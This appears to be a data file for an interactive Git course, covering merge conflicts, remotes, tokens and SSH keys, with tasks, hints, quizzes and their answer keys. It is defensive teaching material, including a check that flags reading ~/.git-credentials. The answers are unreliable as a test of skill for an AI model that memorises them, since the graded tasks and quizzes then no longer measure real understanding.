changes.",promptHtml:"Between <code>&lt;&lt;&lt;&lt;&lt;&lt;&lt; HEAD</code> and <code>=======</code>, what do you see?",optionsHtml:["The oldest version","The version of the branch where you stand","The correct version","The version of the branch that you merge"],explHtml:"Below <code>=======</code> comes the other side, up to <code>&gt;&gt;&gt;&gt;&gt;&gt;&gt;</code> with the name of the branch. With diff3 there is a middle part that starts with <code>|||||||</code>: the version before both changes."},{id:"q2",prompt:"Git merged two branches without a conflict. Is the result correct?",options:["Yes, because Git has checked that both changes work","Yes, if the merge was a fast-forward","Only if both authors are the same person","Not always. Git compares lines, not meaning"],correct:3,explanation:"One side renames a function, the other side adds a new call of the old name. Different lines, no conflict, broken program.",promptHtml:"Git merged two branches without a conflict. Is the result correct?",optionsHtml:["Yes, because Git has checked that both changes work","Yes, if the merge was a fast-forward","Only if both authors are the same person","Not always. Git compares lines, not meaning"],explHtml:"One side renames a function, the other side adds a new call of the old name. Different lines, no conflict, broken program."},{id:"q3",prompt:"During a merge, what does `git checkout --theirs file` give you?",options:["The common old version","An empty file","The version of the branch where you stand","The version of the branch that is being merged"],correct:3,explanation:"Ours is where you stand, theirs is what comes in. In a rebase, the two words are the other way round, because Git stands on the other branch then.",promptHtml:"During a merge, what does <code>git checkout --theirs file</code> give you?",optionsHtml:["The common old version","An empty file","The version of the branch where you stand","The version of the branch that is being merged"],explHtml:"Ours is where you stand, theirs is what comes in. In a rebase, the two words are the other way round, because Git stands on the other branch then."},{id:"q4",prompt:"How do you tell Git that a conflict is solved?",options:["Nothing, Git notices it by itself","Delete the file and commit","`git solve file`, after you have removed the markers","`git add file`, after the markers are gone"],correct:3,explanation:"Git does not check whether markers are left. `git diff --check` does, and a test like the one in this lab does too.",promptHtml:"How do you tell Git that a conflict is solved?",optionsHtml:["Nothing, Git notices it by itself","Delete the file and commit","<code>git solve file</code>, after you have removed the markers","<code>git add file</code>, after the markers are gone"],explHtml:"Git does not check whether markers are left. <code>git diff --check</code> does, and a test like the one in this lab does too."},{id:"q5",prompt:"In a conflict in a login check, one side is stricter than the other. You are not sure which is right. What do you do?",options:["Take your own","`git merge --abort`, and ask both authors","Take the shorter one, it has fewer mistakes","Take the newer one, because it knows about the older one"],correct:1,explanation:"Security checks have been lost in hurried merges more than once. Asking costs five minutes.",promptHtml:"In a conflict in a login check, one side is stricter than the other. You are not sure which is right. What do you do?",optionsHtml:["Take your own","<code>git merge --abort</code>, and ask both authors","Take the shorter one, it has fewer mistakes","Take the newer one, because it knows about the older one"],explHtml:"Security checks have been lost in hurried merges more than once. Asking costs five minutes."}],groups:[{title:"The first conflict",checks:["hit","which","abort","style","solve"]},{title:"Whole files",checks:["logo","gone"]},{title:"What Git cannot see",checks:["silent","fix"]},{title:"One commit, one step back",checks:["squash","undo"]}],walk:`<ol>
<li>Merge <code>paige/times</code>.</li>
<li>Read <code>git status</code>.</li>
<li>Abort.</li>
<li>Set the conflict style.</li>
<li>Merge again, edit, add, commit.</li>
<li>Merge the logo and take their version.</li>
<li>Merge <code>martin/tidy</code> and remove the file.</li>
<li>Merge <code>ops/rename</code> and run the test.</li>
<li>Repair the script and commit.</li>
<li>Squash <code>lily/words</code>.</li>
<li>Revert the merge of the logo.</li>
</ol>
`,lessonHtml:`<p>When two branches change <strong>different</strong> lines, Git joins them by itself. When both change the <strong>same</strong> lines, Git does not guess. It stops and asks you. That is a conflict. It is not an error, and you cannot break anything by looking at it.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How a merge works, and when it stops</li>
<li>Read the markers and solve a conflict</li>
<li>Choose one side as a whole</li>
<li>Why a merge without conflicts still needs a test</li>
<li>Undo a merge</li>
</ul>
<h2 id="s-how-git-merges">How Git merges</h2>
<p>Git looks at three versions: yours, theirs, and the <strong>merge base</strong>, the last commit that both have in common. For each part of a file it asks: who changed it since the base?</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Yours</th>
<th>Theirs</th>
<th>Result</th>
</tr>
</thead>
<tbody><tr>
<td>changed</td>
<td>not changed</td>
<td>yours</td>
</tr>
<tr>
<td>not changed</td>
<td>changed</td>
<td>theirs</td>
</tr>
<tr>
<td>changed</td>
<td>changed in the same way</td>
<td>that change</td>
</tr>
<tr>
<td>changed</td>
<td>changed differently</td>
<td><strong>conflict</strong></td>
</tr>
</tbody></table></div>
<p>Lines next to each other count as the same place.</p>
<h2 id="s-read-a-conflict">Read a conflict</h2>
<pre><code>Auto-merging berths.csv
CONFLICT (content): Merge conflict in berths.csv
Automatic merge failed; fix conflicts and then commit the result.
</code></pre>
<p><code>git status</code> lists the file under <em>Unmerged paths</em>. Inside the file, Git has written both versions:</p>
<pre><code>&lt;&lt;&lt;&lt;&lt;&lt;&lt; HEAD
4,Cormorant,14:00
=======
4,Heron,14:45
&gt;&gt;&gt;&gt;&gt;&gt;&gt; paige/times
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Part</th>
<th>Meaning</th>
</tr>
</thead>
<tbody><tr>
<td><code>&lt;&lt;&lt;&lt;&lt;&lt;&lt; HEAD</code> to <code>=======</code></td>
<td><strong>ours</strong>: the branch where you stand</td>
</tr>
<tr>
<td><code>=======</code> to <code>&gt;&gt;&gt;&gt;&gt;&gt;&gt; paige/times</code></td>
<td><strong>theirs</strong>: the branch that comes in</td>
</tr>
</tbody></table></div>
<p>Both sides are shown, but not what was there before. That is often the missing piece. This setting adds it, between <code>|||||||</code> and <code>=======</code>:</p>
<pre><code class="language-bash">git config --global merge.conflictStyle zdiff3
</code></pre>
<p><code>diff3</code> is the older variant. With the old version in the middle you see <strong>what each side wanted to do</strong>, and that is what you have to combine.</p>
<h2 id="s-solve-it">Solve it</h2>
<ol>
<li>Open the file. Decide what the result must be. It may be one side, the other, or a mixture.</li>
<li>Delete <strong>all</strong> markers.</li>
<li><code>git add file</code> tells Git that it is solved.</li>
<li><code>git commit</code> finishes the merge. The message is ready.</li>
</ol>
<pre><code class="language-bash">git merge --abort            # stop, everything as before
git diff                     # shows the conflict with both sides
git diff --name-only --diff-filter=U     # only the names
git diff --check             # are there markers left?
git log --merge -p           # the commits that caused the conflict
</code></pre>
<p>If you do not understand both changes, do not solve the conflict. Ask the people who made them. Checks for permissions and input have disappeared in hurried merges.</p>
<h2 id="s-one-side-as-a-whole">One side as a whole</h2>
<p>Pictures and other binary files cannot be mixed. For some text files, too, one side is completely right:</p>
<pre><code class="language-bash">git checkout --theirs logo.png     # the incoming version
git checkout --ours logo.png       # my version
git add logo.png
</code></pre>
<h2 id="s-deleted-here-changed-there">Deleted here, changed there</h2>
<pre><code>CONFLICT (modify/delete): contact.txt deleted in martin/tidy and modified in HEAD.
</code></pre>
<p>Git leaves the changed file in your folder. You decide:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Decision</th>
<th>Command</th>
</tr>
</thead>
<tbody><tr>
<td>it stays</td>
<td><code>git add contact.txt</code></td>
</tr>
<tr>
<td>it goes</td>
<td><code>git rm contact.txt</code></td>
</tr>
</tbody></table></div>
<p>Then commit.</p>
<h2 id="s-no-conflict-is-not-no-mistake">No conflict is not no mistake</h2>
<p>Git compares lines. It does not know what they mean. The classic example:</p>
<ul>
<li>One branch <strong>renames</strong> a function, and changes all places that use it.</li>
<li>The other branch <strong>adds</strong> a new place with the old name.</li>
</ul>
<p>No line is changed twice, so there is no conflict. But the program is broken. This is called a <strong>semantic conflict</strong>. Only two things help: run the tests <strong>after</strong> every merge, and read the result. If the merge needs a repair, commit it right away with a clear message, or put it into the merge with <code>git commit --amend</code>.</p>
<h2 id="s-many-small-commits-squash">Many small commits: squash</h2>
<p>A branch with commits called <code>wip</code> and <code>typo</code> does not need all of them in <code>main</code>. <code>--squash</code> brings the result as <strong>one</strong> staged change, which you commit yourself:</p>
<pre><code class="language-bash">git merge --squash lily/words
git commit -m &quot;Say how often the board is updated&quot;
</code></pre>
<p>Git does not remember this as a merge: the new commit has one parent, and <code>git branch --merged</code> does not list the branch. On hosting sites you find the same choice as a button.</p>
<h2 id="s-undo-a-merge">Undo a merge</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Situation</th>
<th>Command</th>
</tr>
</thead>
<tbody><tr>
<td>still in conflict</td>
<td><code>git merge --abort</code></td>
</tr>
<tr>
<td>just merged, nobody has it yet</td>
<td><code>git reset --hard ORIG_HEAD</code></td>
</tr>
<tr>
<td>others have it already</td>
<td><code>git revert -m 1 &lt;merge commit&gt;</code></td>
</tr>
</tbody></table></div>
<p>A merge has two parents. <code>-m 1</code> says that the first one, <code>main</code>, is the side to return to. A warning: after a reverted merge, Git believes that the commits of the branch are already in. If you want them later, you must first revert the revert.</p>
<h2 id="s-in-the-simulation">In the simulation</h2>
<p>You solve conflicts in the Text Editor or in nano. Real code editors show the same markers with buttons such as <em>Accept current</em> and <em>Accept incoming</em>. Ours and theirs, that is all they do.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://git-scm.com/book/en/v2/Git-Tools-Advanced-Merging" target="_blank" rel="noopener noreferrer">Pro Git: Advanced Merging</a></li>
<li><a href="https://git-scm.com/docs/git-merge" target="_blank" rel="noopener noreferrer">The manual of git merge</a></li>
<li><a href="https://git-scm.com/docs/howto/revert-a-faulty-merge" target="_blank" rel="noopener noreferrer">How to revert a faulty merge</a></li>
</ul>
`,module:"26-git"},{schema_version:1,id:"06-remotes",title:"Remotes, push and pull",summary:'Connect your repository with a hosting site, exchange commits with colleagues, and get past the famous message "rejected".',track:"core",difficulty:"intermediate",estimated_minutes:60,tags:["git","remote","push","pull","token","ssh"],objectives:["Clone a repository with a token of the smallest possible size","Push and pull and fetch","Handle a rejected push","Track branches and tidy them up","Use SSH keys for Git"],standards:{mitre_attack:["T1552.001","T1528","T1213.003"],nist:["SP 800-218"],cwe:["CWE-522"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["git"],world:{host:"dev01",ip:"10.20.4.31"},apps:["terminal","boatyard","gitgraph","files","guide"],open:["terminal","boatyard"],banner:!1,notify:{title:"From: Paige Riley",body:"The berth board now lives on Boatyard, so that we all work on the same history. Your account is learner, the password is shellschool. For Git itself you need a token. Please do not make one that can open everything.",icon:"boatyard"},files:[{path:"/home/learner/boatyard-host-key.txt",age:3,content:`From the help pages of Boatyard

boatyard.example  ED25519  SHA256:LQXGj0pim/h9GHj2I9wKYs4olSKk1/+u+pBJUNG81XY
`}],git:{show:"/home/learner/berth-board",tab:"hist",hub:{at:"/harbourline/berth-board",repos:[{name:"harbourline/berth-board",desc:"Which ship lies at which berth of Harbourline",steps:[{c:"Add the berth list",by:"mary",days:60,f:{"berths.csv":`berth,ship,since
1,Albatross,2026-09-01
2,Sandpiper,2026-10-19
3,free,
4,Cormorant,2026-11-17
5,Petrel,2026-09-20
6,Gannet,2026-10-19
`,"README.md":`# Berth board

Which ship lies at which berth of Harbourline.
`}},{b:"old-map",by:"martin"},{c:"Try a map of the harbour",by:"martin",days:50,f:{"map.txt":`~~~ 1 2 3 ~~~
`}},{sw:"main"},{c:"Add the script that prints the board",by:"paige",days:40,f:{"show.sh":{mode:"100755",data:`#!/usr/bin/env bash
column -t -s, berths.csv
`}}},{c:"Add opening hours",by:"lily",days:2,a:{"README.md":`
The harbour office is open from 06:00 to 22:00.
`}}]},{name:"harbourline/payroll",desc:"Salaries. Only for people who need it",steps:[{c:"Start",by:"mary",days:90,f:{"README.md":`# Payroll
`}}]},{name:"harbourline/crane-plan",desc:"Shifts of the cranes",steps:[{c:"Start",by:"paige",days:80,f:{"README.md":`# Crane plan
`}}]}],script:[{on:"push",branch:"/^main$/",by:"paige",repo:"harbourline/berth-board",steps:[{c:"Tern arrives at berth 5",by:"paige",r:{"berths.csv":["5,Petrel,2026-09-20","5,Tern,2026-11-18"]}}]},{on:"push",branch:"/tides/",by:"martin",repo:"harbourline/berth-board",steps:[{del:"old-map"}]}]}}},checks:[{id:"look",title:"Open the repository `harbourline/berth-board` on Boatyard. Who made the newest commit?",type:"answer_submitted",prompt:"Name or login",accept:["Lily Bright","lily"],see:{t:"Names on the well-known sites",id:"s-names-on-the-well-known-sites"},near:[{k:"ans",v:"mary",html:"She made the first commit. Look at the line above the list of files."},{k:"ans",v:"paige",html:"Close, she made the one before. Look at the line above the list of files."}],hints:["The window Tidebrowser is open at the right page already. Its address is <code>boatyard.example/harbourline/berth-board</code>.","Look at the grey line on top of the files: a picture, a name, and the message Add opening hours.","The newest commit is by <strong>Lily Bright</strong>."],learnHtml:"A hosting site shows the same history as your terminal, but in the browser, for the whole team. The line above the list of files is the newest commit, with its author.",answer:{v:"Lily Bright"},titleHtml:"Open the repository <code>harbourline/berth-board</code> on Boatyard. Who made the newest commit?"},{id:"token",title:"Make a personal access token on Boatyard: only for `harbourline/berth-board`, contents read and write, with an end date",detail:"Your picture at the top right, Settings, Personal access tokens.",type:"simulated_state",condition:"token(harbourline/berth-board, write)",see:{t:"Tokens",id:"s-tokens"},near:[{k:"if",cond:"hub-token && !token(harbourline/berth-board, write)",html:"Your token does not fit yet. It should open exactly one repository, with Contents: Read and write, and it needs an end date. Revoke it and make a new one."}],hints:["Click your round picture at the top right, then Settings, then Personal access tokens. There is a button Generate new token.","Choose only one repository, and only what Git needs to push: Contents.","Open <code>boatyard.example/settings/tokens/new</code>. Type a name such as dev01. Leave 30 days, and Only select repositories. Tick <code>harbourline/berth-board</code>. Set Contents to Read and write. Click Generate token. The token is shown once, so leave that page open for the next task."],learnHtml:"Git will ask for a password, but the site does not accept your real one there. A token is a password for one purpose. Choose only this repository, only the contents, and an end date. Then a thief gets very little.",answer:{steps:["Open <code>boatyard.example/settings/tokens/new</code>.","Type a name such as dev01.","Leave 30 days, and Only select repositories.","Tick <code>harbourline/berth-board</code>.","Set Contents to Read and write.","Click Generate token.","The token is shown once, so leave that page open for the next task."]},titleHtml:"Make a personal access token on Boatyard: only for <code>harbourline/berth-board</code>, contents read and write, with an end date",detailHtml:"Your picture at the top right, Settings, Personal access tokens."},{id:"clone",title:"Clone the repository over HTTPS into your home folder. Git asks for your name `learner`, and for the password: that is the token",type:"simulated_state",condition:"repo(/home/learner/berth-board) && remoteLike(/home/learner/berth-board, origin, /boatyard/)",see:{t:"Clone",id:"s-clone"},near:[{k:"if",cond:"git-auth == password",html:"That was the password of your account. Git needs the token that you made on Boatyard."},{k:"if",cond:"git-auth == wrong",html:"Boatyard does not know this token. Copy it again from the page Personal access tokens. If the page is gone, make a new one."},{k:"if",cond:"git-auth == expired",html:"This token has expired. Make a new one."},{k:"cmd",re:"^git clone git@",fl:"",html:"That is the SSH address. We come to that in the last tasks. Use the one with <code>https://</code>."}],hints:["The command is <code>git clone</code> with the HTTPS address. You find it under the green button Code on the page of the repository.","If you do not want to paste the token each time, first run <code>git config --global credential.helper store</code>. The lesson explains what that means.","Type <code>git clone https://boatyard.example/harbourline/berth-board.git</code>. Then type <code>learner</code>. Then paste the token and press Enter."],learnHtml:"Now the terminal. Git asks two questions. The user name is your login on the site. The password is the token: use the small terminal button next to it, or copy and paste. You see nothing while it goes in. That is normal.",answer:{steps:["Type <code>git clone https://boatyard.example/harbourline/berth-board.git</code>.","Then type <code>learner</code>.","Then paste the token and press Enter."]},titleHtml:"Clone the repository over HTTPS into your home folder. Git asks for your name <code>learner</code>, and for the password: that is the token"},{id:"origin",title:"Under which short name does your copy remember the address?",type:"answer_submitted",prompt:"Name",accept:["origin"],see:{t:"Clone",id:"s-clone"},near:[],hints:["Go into the new folder and ask for the remotes.","<code>cd ~/berth-board</code>, then <code>git remote -v</code>.","The name in the first column is <strong>origin</strong>."],learnHtml:"A clone remembers where it came from. The address is long, so it gets a short name. You could choose another one, but nearly everybody keeps the standard.",answer:{v:"origin"},titleHtml:"Under which short name does your copy remember the address?"},{id:"push",title:"In `~/berth-board`, add the line `7,free,` to `berths.csv`, commit it, and push it to Boatyard",type:"simulated_state",condition:"fileLike(hub:harbourline/berth-board, main, berths.csv, /^7,free/m)",see:{t:"Push",id:"s-push"},near:[{k:"if",cond:"fileLike(/home/learner/berth-board, main, berths.csv, /^7,free/m)",html:"Committed on your computer. Now <code>git push</code>."},{k:"if",cond:"exists(/home/learner/berth-board/berths.csv) && changed(/home/learner/berth-board, berths.csv)",html:"Changed, but not committed. <code>git commit -am &quot;Add berth 7&quot;</code>."},{k:"if",cond:"git-push-rejected ~ /fetch first/",html:"Somebody was faster. <code>git pull --rebase</code>, then <code>git push</code>."}],hints:["Three steps: change the file, commit, push.","<code>echo &quot;7,free,&quot; &gt;&gt; berths.csv</code>, then <code>git commit -am &quot;Add berth 7&quot;</code>.","Then <code>git push</code>."],learnHtml:"A commit is only on your computer until you push it. After the push, reload the page on Boatyard: your commit is there, with your name.",answer:{cmds:["cd ~/berth-board",'echo "7,free," >> berths.csv','git commit -am "Add berth 7"',"git push"]},titleHtml:"In <code>~/berth-board</code>, add the line <code>7,free,</code> to <code>berths.csv</code>, commit it, and push it to Boatyard"},{id:"rej",title:"The ship `Kestrel` arrives at berth 3. Write that into the file, commit it, and push again. It is rejected",type:"simulated_state",condition:"fileLike(/home/learner/berth-board, main, berths.csv, /^3,Kestrel/m) && git-push-rejected ~ /fetch first|fast-forward/",see:{t:"Rejected",id:"s-rejected"},near:[{k:"if",cond:"exists(/home/learner/berth-board/berths.csv) && fileLike(/home/learner/berth-board, main, berths.csv, /^3,Kestrel/m)",html:"Committed. Now try <code>git push</code>, and see what happens."},{k:"cmd",re:"^git push .*(-f|--force)",fl:"",html:"Careful! That overwrites the work of a colleague. Never do this on a shared branch."}],hints:["Change berth 3 to <code>3,Kestrel,2026-11-18</code>, commit, push.","<code>sed -i &#39;s/^3,free,/3,Kestrel,2026-11-18/&#39; berths.csv</code>, then <code>git commit -am &quot;Move Kestrel to berth 3&quot;</code>.","Then <code>git push</code>, and read the hint that Git prints."],learnHtml:"While you were working, Paige pushed a commit. The server would lose it if it accepted your version of <code>main</code>. So it says no. This is protection, not a problem with your work.",answer:{cmds:["sed -i 's/^3,free,/3,Kestrel,2026-11-18/' berths.csv",'git commit -am "Move Kestrel to berth 3"',"git push"]},titleHtml:"The ship <code>Kestrel</code> arrives at berth 3. Write that into the file, commit it, and push again. It is rejected"},{id:"news",title:"Somebody was faster. Fetch the news without changing your files. Which ship did Paige add?",type:"answer_submitted",prompt:"Ship",accept:["Tern"],see:{t:"Fetch and pull",id:"s-fetch-and-pull"},near:[{k:"ans",v:"Petrel",html:"Petrel was there before. Look at the line with the plus."},{k:"ans",v:"Kestrel",html:"That is your own ship. What did Paige write?"}],hints:["<code>git fetch</code>, then compare <code>main</code> with <code>origin/main</code>.","<code>git log --oneline main..origin/main</code> shows what is new there. <code>git show origin/main</code> shows the change.","Paige wrote that <strong>Tern</strong> arrives at berth 5."],learnHtml:"Fetch downloads the commits and moves only the note <code>origin/main</code>. Your files stay as they are. So you can look at the news in peace before you take them.",answer:{v:"Tern"},titleHtml:"Somebody was faster. Fetch the news without changing your files. Which ship did Paige add?"},{id:"pull",title:"Bring her commit in, with yours on top of it, without a merge commit. Then push",type:"simulated_state",condition:"fileLike(hub:harbourline/berth-board, main, berths.csv, /^3,Kestrel/m) && fileLike(hub:harbourline/berth-board, main, berths.csv, /^5,Tern/m) && linear(hub:harbourline/berth-board, main) && same(/home/learner/berth-board, main, origin/main)",see:{t:"Rejected",id:"s-rejected"},near:[{k:"if",cond:"git-diverged",html:"Git asks you to decide. Choose rebase: <code>git pull --rebase</code>."},{k:"if",cond:"exists(/home/learner/berth-board/.git) && !linear(/home/learner/berth-board, main)",html:"You made a merge commit. That is a valid way too, but the task asks for a straight line. If it is not pushed yet: <code>git reset --hard HEAD~1</code>, then <code>git pull --rebase</code>."},{k:"if",cond:"exists(/home/learner/berth-board/.git) && fileLike(/home/learner/berth-board, main, berths.csv, /^5,Tern/m) && fileLike(/home/learner/berth-board, main, berths.csv, /^3,Kestrel/m)",html:"Both commits are in your branch now. <code>git push</code>."}],hints:["<code>git pull</code> has an option for this way.","<code>git pull --rebase</code>, then <code>git push</code>."],learnHtml:"Both sides have one new commit. With rebase, Git takes hers first and then puts yours on top. The history stays one straight line, and the push is accepted.",answer:{cmds:["git pull --rebase","git push"]},titleHtml:"Bring her commit in, with yours on top of it, without a merge commit. Then push"},{id:"up",title:"Make a branch `notes/tides` with a new file `tides.md`, and push it so that it remembers its partner on the server",type:"simulated_state",condition:"tracks(/home/learner/berth-board, notes/tides, origin/notes/tides) && intree(hub:harbourline/berth-board, notes/tides, tides.md)",see:{t:"Push",id:"s-push"},near:[{k:"if",cond:"intree(hub:harbourline/berth-board, notes/tides, tides.md)",html:"It is on the server, but the branch does not know its partner. <code>git push -u origin notes/tides</code>."},{k:"if",cond:"exists(/home/learner/berth-board/.git) && branch(/home/learner/berth-board, notes/tides)",html:"The branch exists here. Commit the file, then push with <code>-u</code>: <code>git push -u origin notes/tides</code>."}],hints:["<code>git switch -c notes/tides</code>, make the file, add and commit it.","For the first push: <code>git push -u origin notes/tides</code>.","<code>git switch -c notes/tides</code>, <code>echo &quot;# Tides&quot; &gt; tides.md</code>, <code>git add tides.md</code>, <code>git commit -m &quot;Start notes about tides&quot;</code>, <code>git push -u origin notes/tides</code>."],learnHtml:"The server does not know your new branch yet. With <code>-u</code> you create it there and tie the two together. From then on, a plain <code>git push</code> is enough on this branch.",answer:{cmds:["git switch -c notes/tides",'echo "# Tides" > tides.md',"git add tides.md",'git commit -m "Start notes about tides"',"git push -u origin notes/tides"]},titleHtml:"Make a branch <code>notes/tides</code> with a new file <code>tides.md</code>, and push it so that it remembers its partner on the server"},{id:"prune",title:"Martin has deleted the branch `old-map` on the server. Your copy still lists it. Fetch in a way that removes it",type:"simulated_state",condition:"repo(/home/learner/berth-board) && noref(/home/learner/berth-board, refs/remotes/origin/old-map) && nobranch(hub:harbourline/berth-board, old-map)",see:{t:"Tidy up",id:"s-tidy-up"},near:[{k:"cmd",re:"^git push .*--delete",fl:"",html:"It is gone on the server already. Only your notes are old: <code>git fetch --prune</code>."},{k:"cmd",re:"^git branch -d",fl:"",html:"That is for your own branches. For the notes about the server: <code>git fetch --prune</code>."}],hints:["<code>git branch -r</code> still shows <code>origin/old-map</code>. <code>git fetch</code> has an option that removes such leftovers.","<code>git fetch --prune</code>"],learnHtml:"Your copy keeps its notes about the server until you tell it to clean them. After some months, such a list is full of branches that do not exist any more, and nobody knows which ones are real.",answer:{cmds:["git fetch --prune"]},titleHtml:"Martin has deleted the branch <code>old-map</code> on the server. Your copy still lists it. Fetch in a way that removes it"},{id:"ssh",title:"Change to SSH: make a key, give the public half to Boatyard, set the new address, and fetch once",detail:"Compare the fingerprint of the server with `~/boatyard-host-key.txt`.",type:"simulated_state",condition:"remoteLike(/home/learner/berth-board, origin, /^(ssh:\\/\\/)?git@boatyard\\.example/) && git-auth == key",see:{t:"SSH",id:"s-ssh"},near:[{k:"if",cond:"hub-private-pasted && !hub-key",html:"That was the private half. It must stay on your computer. Take the file that ends in <code>.pub</code>."},{k:"if",cond:"git-auth == no key",html:"Boatyard does not know your key yet. Add the content of <code>~/.ssh/id_ed25519.pub</code> under Settings, SSH and signing keys, as an Authentication Key."},{k:"if",cond:"hub-key && exists(/home/learner/berth-board/.git) && !remoteLike(/home/learner/berth-board, origin, /git@/)",html:"Boatyard knows your key. Now change the address: <code>git remote set-url origin git@boatyard.example:harbourline/berth-board.git</code>."},{k:"if",cond:"hub-signkey && !hub-key",html:"You added it as a signing key. For the connection, choose the type Authentication Key."},{k:"if",cond:"exists(/home/learner/berth-board/.git) && remoteLike(/home/learner/berth-board, origin, /git@/)",html:"The address is changed. Test it: <code>git fetch</code>."}],hints:["There are four steps: a key, Boatyard, the address, a fetch. The lesson has the commands.","On Boatyard: Settings, SSH and signing keys. There is a button that reads the file from this computer. Take the one with <code>.pub</code>.","Run <code>ssh-keygen -t ed25519</code>. On Boatyard, open Settings, then SSH and signing keys, and add the file that ends in <code>.pub</code>. Run <code>git remote set-url origin git@boatyard.example:harbourline/berth-board.git</code>. Run <code>git fetch</code>, compare the fingerprint with <code>cat ~/boatyard-host-key.txt</code>, and answer <code>yes</code>."],learnHtml:"With SSH, no secret travels to the site at all. Your private key stays on this computer and only proves that it is there. Compare the fingerprint of the server once, then your computer remembers it.",answer:{steps:["Run <code>ssh-keygen -t ed25519</code>.","On Boatyard, open Settings, then SSH and signing keys, and add the file that ends in <code>.pub</code>.","Run <code>git remote set-url origin git@boatyard.example:harbourline/berth-board.git</code>.","Run <code>git fetch</code>, compare the fingerprint with <code>cat ~/boatyard-host-key.txt</code>, and answer <code>yes</code>."]},titleHtml:"Change to SSH: make a key, give the public half to Boatyard, set the new address, and fetch once",detailHtml:"Compare the fingerprint of the server with <code>~/boatyard-host-key.txt</code>."},{id:"gone",title:"The token is not needed any more. Revoke it on Boatyard, or delete the file in which Git has stored it",detail:"Look at `~/.git-credentials` first, if you have it.",type:"simulated_state",condition:"remoteLike(/home/learner/berth-board, origin, /git@/) && git-auth && !token(harbourline/berth-board, write) || remoteLike(/home/learner/berth-board, origin, /git@/) && gitconfLike(global, credential.helper, /store/) && gone(/home/learner/.git-credentials)",see:{t:"Tokens",id:"s-tokens"},near:[{k:"cmd",re:"^cat .*git-credentials",fl:"",html:"There it is, readable for every program of your account. Delete the file, or revoke the token on Boatyard."}],hints:["On Boatyard: Settings, Personal access tokens, Revoke. That is the thorough way, because it works for every copy of the token.","If you have the file, you can also delete it: <code>rm ~/.git-credentials</code>."],learnHtml:"A secret that nobody uses is only a risk. If you used the helper <code>store</code>, look into <code>~/.git-credentials</code>: your token stands there in plain text. Programs that steal passwords look exactly there.",answer:{cmds:["rm ~/.git-credentials"]},titleHtml:"The token is not needed any more. Revoke it on Boatyard, or delete the file in which Git has stored it",detailHtml:"Look at <code>~/.git-credentials</code> first, if you have it."}],flags:[],quiz:[{id:"q1",prompt:"What is the difference between `git fetch` and `git pull`?",options:["`fetch` only downloads, `pull` also merges or rebases","There is none","`pull` downloads only the current branch","`fetch` is for SSH addresses, `pull` is for HTTPS addresses"],correct:0,explanation:"`git pull` is `git fetch` followed by `git merge` or `git rebase`. Fetch is always safe.",promptHtml:"What is the difference between <code>git fetch</code> and <code>git pull</code>?",optionsHtml:["<code>fetch</code> only downloads, <code>pull</code> also merges or rebases","There is none","<code>pull</code> downloads only the current branch","<code>fetch</code> is for SSH addresses, <code>pull</code> is for HTTPS addresses"],explHtml:"<code>git pull</code> is <code>git fetch</code> followed by <code>git merge</code> or <code>git rebase</code>. Fetch is always safe."},{id:"q2",prompt:"Your push is rejected with fetch first. What do you do?",options:["`git push --force`, because your work is newer than theirs","Delete the branch on the server","Clone again and copy your files into it","Fetch, join the news with your work, push again"],correct:3,explanation:"Force would throw away the commits of your colleague. The message means exactly what it says: there is something that you do not have yet.",promptHtml:"Your push is rejected with fetch first. What do you do?",optionsHtml:["<code>git push --force</code>, because your work is newer than theirs","Delete the branch on the server","Clone again and copy your files into it","Fetch, join the news with your work, push again"],explHtml:"Force would throw away the commits of your colleague. The message means exactly what it says: there is something that you do not have yet."},{id:"q3",prompt:"Which token would you give to a computer that only has to clone one repository?",options:["All repositories, read only","This repository, contents read-only, 30 days","All repositories, read and write, no end date","Your password"],correct:1,explanation:"If it is stolen, the thief can read one repository for a few days. This idea is called least privilege.",promptHtml:"Which token would you give to a computer that only has to clone one repository?",optionsHtml:["All repositories, read only","This repository, contents read-only, 30 days","All repositories, read and write, no end date","Your password"],explHtml:"If it is stolen, the thief can read one repository for a few days. This idea is called least privilege."},{id:"q4",prompt:"What does `credential.helper store` do?",options:["It sends the token to the site","It writes your token as plain text into a file","It encrypts your token with the password of your computer","It asks for the token every time"],correct:1,explanation:"Handy, but every program that runs under your account can read it. Malware looks for this file. Better helpers keep it in the password store of the system, and `cache` keeps it in memory for some minutes.",promptHtml:"What does <code>credential.helper store</code> do?",optionsHtml:["It sends the token to the site","It writes your token as plain text into a file","It encrypts your token with the password of your computer","It asks for the token every time"],explHtml:"Handy, but every program that runs under your account can read it. Malware looks for this file. Better helpers keep it in the password store of the system, and <code>cache</code> keeps it in memory for some minutes."},{id:"q5",prompt:"What is `origin/main`?",options:["A tag for the first commit","The branch `main` on the server, as it is at this moment","A note of where `main` was when you last asked","A second repository in your home folder"],correct:2,explanation:"It moves only with fetch, pull and push. That is why `git status` can say up to date although the server has news.",promptHtml:"What is <code>origin/main</code>?",optionsHtml:["A tag for the first commit","The branch <code>main</code> on the server, as it is at this moment","A note of where <code>main</code> was when you last asked","A second repository in your home folder"],explHtml:"It moves only with fetch, pull and push. That is why <code>git status</code> can say up to date although the server has news."}],groups:[{title:"Get your copy",checks:["look","token","clone","origin"]},{title:"Give and take",checks:["push","rej","news","pull"]},{title:"Branches on the server",checks:["up","prune"]},{title:"A better key",checks:["ssh","gone"]}],walk:`<ol>
<li>Look at the repository on Boatyard.</li>
<li>Make a small token.</li>
<li>Clone.</li>
<li>Look at <code>git remote -v</code>.</li>
<li>Commit and push.</li>
<li>Commit again. The push is rejected.</li>
<li>Fetch and look.</li>
<li>Pull with rebase and push.</li>
<li>Push a new branch with <code>-u</code>.</li>
<li>Fetch with <code>--prune</code>.</li>
<li>Change to SSH.</li>
<li>Get rid of the token.</li>
</ol>
`,lessonHtml:`<p>Every copy of a Git repository is complete. A <strong>remote</strong> is another copy that you exchange commits with. In a team, that is usually one copy on a <strong>hosting site</strong>. In this module, the site is called <strong>Boatyard</strong>. It is invented, but it works like the well-known ones.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>Clone a repository with a token that can do only what it must</li>
<li>Push your commits, and fetch those of others</li>
<li>What to do when a push is rejected</li>
<li>Branches on the server</li>
<li>SSH keys instead of tokens</li>
</ul>
